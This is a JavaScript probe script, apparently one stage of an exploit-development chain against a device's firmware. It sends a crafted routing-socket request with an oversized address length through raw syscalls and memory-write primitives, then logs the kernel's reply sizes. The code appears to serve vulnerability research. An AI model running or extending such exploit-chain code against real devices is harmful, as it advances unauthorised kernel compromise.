// p908 -- which address slot does 14.10 replace in the AF_ROUTE reply? (bench hex0x42424242, 2026-12-14)
//
// WHY: findings/ROUTESOCK_PATH_13_60.md decodes the routing socket's reply builder (rt_msg2) in
// the 13.60 image. For the request p901 sends (DST sa_len 0x58 + AUTHOR sa_len 0xff) it would
// emit 0x98 + 0x58 + 0x100 = 0x1f0. The reply MEASURED on 14.10 is 0x1c8 = 0x98 + 0x30 + 0x100
// (p901, 6 runs). So on 14.10 the DST that reaches the reply carries a sa_len in (0x28, 0x30]
// that no decoded 13.60 path produces. One run, read-only, splits the request to see which
// slot is replaced: the same 496-byte buffer, only rtm_addrs changed.
//
//   r0  socket; setsockopt; write(addrs=0x1, DST only); nanosleep; recvfrom; close   (fd 5)
//   r1  judge r0's reply; then the same six calls with addrs=0x40 (AUTHOR only)
//   r2  judge r1's reply; then the same six calls with addrs=0x41 (both: the p901 control)
//   r3  judge r2's reply; RS_SUM
// Each step is one socket's whole life inside one round (the shape p901 ran 6/6); the fd is
// 5 by the chain's standard flow and is checked against the socket call's own return on the
// next round. A step whose fd or write length is off is marked STEP_INVALID and never used.
// The reply is read on the device: rtm_msglen, rtm_addrs, the DST sockaddr's sa_len (+0x98)
// and family (+0x99), and the sa_len at the offset that follows DST, so the replaced length
// is read, not inferred from the total.
//
// READING (expected from the 13.60 rt_msg2 arithmetic):
//   0x1  -> 0xf0 = 0x98 + 0x58      DST echoed as sent
//   0x40 -> 0x198 = 0x98 + 0x100    AUTHOR echoed as sent
//   0x41 -> 0x1c8 (p901)            if the two above hold, 0x1c8 cannot come from 0x58 + 0xff:
//                                    the 14.10 reply carries a DST of sa_len 0x29..0x30
//   0x1  -> anything else: that length minus 0x98 is the DST sa_len 14.10 really uses.
// Read-only: socket, setsockopt, write, nanosleep, recvfrom, close. No kernel write.
// errno is read only after a -1. Re-assignable globals only.
var REQ_HEX = 'f0010504000000000000000041000000000000003412000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000005802aaaa7f000001aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaff1caaaaaaaaaaaa00000000adde000001000000adde000002000000adde000003000000adde000004000000adde000005000000adde000006000000adde000007000000adde000008000000adde000009000000adde00000a000000adde00000b000000adde00000c000000adde00000d000000adde0000aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa';

function rs_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 4;

  let tags = [];
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const sc = (id, args, tag) => { tags.push(tag); return { rax: id, address: T.syscall_wrapper, args: args }; };

  if (!globalThis.RS) {
    const S0 = { SOCKET: 0x61, SETSOCKOPT: 0x69, WRITE: 4, NANOSLEEP: 0xf0, RECVFROM: 0x1d, CLOSE: 6, res: [] };
    globalThis.RS = S0;
    S0.req = malloc(0x200);
    S0.rep = malloc(0x200);
    S0.tv = malloc(0x20); S0.ts = malloc(0x20); S0.ts2 = malloc(0x20);
    for (let i = 0; i < 496; i++) write8(S0.req + i, parseInt(REQ_HEX.substr(i * 2, 2), 16));
    write64(S0.tv, 1); write64(S0.tv + 8, 0);
    write64(S0.ts, 1); write64(S0.ts + 8, 0);
    globalThis.PROBE_OUTPUTS = [
      { addr: S0.rep, length: 32, tag: 'rep_000' },
      { addr: S0.rep + 0x98, length: 32, tag: 'rep_098' },
    ];
  }
  const S = globalThis.RS;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 0 : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const base = native_context.stage.backing;
  const u16 = a => stage_view.getUint16(a - base, true);
  const u32 = a => stage_view.getUint32(a - base, true);
  const u8 = a => stage_view.getUint8(a - base);

  // one step = one socket's whole life inside one round: open, timeout, write, sleep, recv, close.
  // The fd is 5 by the chain's standard flow (p901, 6/6) and is verified from the socket call's
  // own return on the next round; a mismatch voids the step instead of using a wrong fd.
  const step = (addrs, tag) => {
    write32(S.req + 0x0c, addrs);
    S.pending = tag;
    return [
      sc(S.SOCKET, [17, 3, 0], tag + '_sock'),
      sc(S.SETSOCKOPT, [5, 0xffff, 0x1006, S.tv, 16], tag + '_sockopt'),
      sc(S.WRITE, [5, S.req, 0x1f0], tag + '_write'),
      sc(S.NANOSLEEP, [S.ts, S.ts2], tag + '_sleep'),
      sc(S.RECVFROM, [5, S.rep, 0x1f0, 0, 0, 0], tag + '_recv'),
      sc(S.CLOSE, [5], tag + '_close'),
    ];
  };
  // results of a step, read one round later: P = [pid, sock_fd, sockopt, write, sleep, recv, close]
  const judge = (tag, expected) => {
    const fd = s64(P[1]), wr = s64(P[3]), rc = s64(P[5]), cl = s64(P[6]);
    const fdOk = fd === 5, wrOk = wr === 0x1f0;
    if (!fdOk || !wrOk) {
      beacon('RS_STEP', 'step=' + tag + '|fd=' + fd + '|write=' + wr + '|verdict=STEP_INVALID|done=1');
      flush_beacons(); S.res.push({ tag: tag, mlen: -1, valid: false }); return;
    }
    const mlen = u16(S.rep) & 0xffff, addrs = u32(S.rep + 0x0c);
    const dstLen = u8(S.rep + 0x98), dstFam = u8(S.rep + 0x99);
    const nextOff = 0x98 + ((dstLen + 7) & ~7);
    const nxLen = (nextOff + 1 < 0x200) ? u8(S.rep + nextOff) : -1;
    beacon('RS_STEP', 'step=' + tag + '|recv=' + rc + '|mlen=0x' + mlen.toString(16) + '(exp 0x' + expected.toString(16) + ')' +
      '|addrs=0x' + addrs.toString(16) + '|dst_sa_len=0x' + dstLen.toString(16) + '|dst_fam=' + dstFam +
      '|next_off=0x' + nextOff.toString(16) + '|next_sa_len=' + (nxLen < 0 ? 'na' : '0x' + nxLen.toString(16)) +
      '|mlen_ok=' + (mlen === expected ? 1 : 0) + '|close=' + cl + '|done=1');
    flush_beacons();
    S.res.push({ tag: tag, mlen: mlen, expected: expected, dstLen: dstLen, nxLen: nxLen, valid: true });
  };

  let plan;
  if (r === 0) {
    S.phase = 'dst'; S.next = 'author';
    plan = step(0x1, 'dst_only');
  } else if (r === 1) {
    if (S.done) { plan = getpid(); }
    else {
    judge('dst_only', 0xf0);
    S.phase = 'author'; S.next = 'both';
    plan = step(0x40, 'author_only');
    }
  } else if (r === 2) {
    if (S.done) { plan = getpid(); }
    else {
    judge('author_only', 0x198);
    S.phase = 'both'; S.next = 'sum';
    plan = step(0x41, 'both_ctl');
    }
  } else {
    if (S.done) { plan = getpid(); }
    else {
    judge('both_ctl', 0x1c8);
    const a = S.res[0], b = S.res[1], c = S.res[2];
    const ctlOk = c.valid && c.mlen === 0x1c8;
    let verdict;
    if (!(a.valid && b.valid && c.valid)) verdict = 'VOID_a_step_was_invalid';
    else if (!ctlOk) verdict = 'VOID_control_not_0x1c8';
    else if (a.mlen === 0xf0 && b.mlen === 0x198) verdict = 'BOTH_ECHOED_yet_0x41_gives_0x1c8';
    else if (a.mlen !== 0xf0) verdict = 'DST_REPLACED_sa_len_0x' + (a.mlen - 0x98).toString(16);
    else verdict = 'AUTHOR_REPLACED_len_0x' + (b.mlen - 0x98).toString(16);
    beacon('RS_SUM', 'dst_only=0x' + a.mlen.toString(16) + '|author_only=0x' + b.mlen.toString(16) + '|both=0x' + c.mlen.toString(16) +
      '|ctl_ok=' + (ctlOk ? 1 : 0) + '|verdict=' + verdict + '|done=1');
    flush_beacons();
    plan = getpid();
    }
  }

  globalThis.POC_TAGS = tags;
  return plan;
}

function rs_done() {
  return (globalThis.POC_ROUND || 0) >= 3;
}

var poc_run = rs_run;
var poc_done = rs_done;
